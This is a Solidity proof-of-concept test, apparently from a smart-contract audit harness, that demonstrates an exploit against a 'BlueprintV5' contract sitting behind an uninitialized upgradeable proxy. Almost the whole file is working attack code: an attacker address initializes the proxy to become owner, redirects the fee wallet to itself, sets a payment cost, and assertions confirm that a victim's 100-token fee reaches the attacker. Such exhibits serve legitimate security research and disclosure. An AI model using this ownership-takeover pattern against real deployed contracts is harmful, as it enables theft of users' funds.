// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SimpleProxy_230_L04_r2 {
    address immutable impl;

    constructor(address _impl) {
        impl = _impl;
    }

    fallback() external payable {
        address _impl = impl;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), _impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}

contract Exploit_230_L04_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);
    bytes32 constant PID = keccak256("pid-l04-proxy");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_mistake", 1);

        // Simulate the real deployment: protocol behind an upgradeable proxy
        // that has not yet been initialized.
        SimpleProxy_230_L04_r2 proxy = new SimpleProxy_230_L04_r2(address(blueprint));
        address protocol = address(proxy);

        // Fund victim before registering snapshots.
        mockToken.mint(VICTIM, 1000e18);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(protocol);

        // Attacker initializes the uninitialized proxy, becoming owner.
        vm.prank(ATTACKER);
        BlueprintV5(protocol).initialize();
        assertEq(BlueprintV5(protocol).owner(), ATTACKER, "attacker not owner");

        // Attacker redirects protocol fees to themselves.
        vm.prank(ATTACKER);
        BlueprintV5(protocol).setFeeCollectionWalletAddress(ATTACKER);

        // Attacker configures payment token and cost on the proxy.
        vm.startPrank(ATTACKER);
        BlueprintV5(protocol).addPaymentAddress(address(mockToken));
        BlueprintV5(protocol).setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.stopPrank();

        // Victim approves the protocol (proxy) and triggers a fee-bearing flow.
        vm.prank(VICTIM);
        mockToken.approve(protocol, type(uint256).max);

        uint256 before = mockToken.balanceOf(ATTACKER);
        vm.prank(VICTIM);
        BlueprintV5(protocol).createAgentWithToken(
            PID, "proposal", address(0), "https://app.crestal.network", address(mockToken)
        );
        assertEq(mockToken.balanceOf(ATTACKER) - before, 100e18, "fee not redirected to attacker");
    }
}
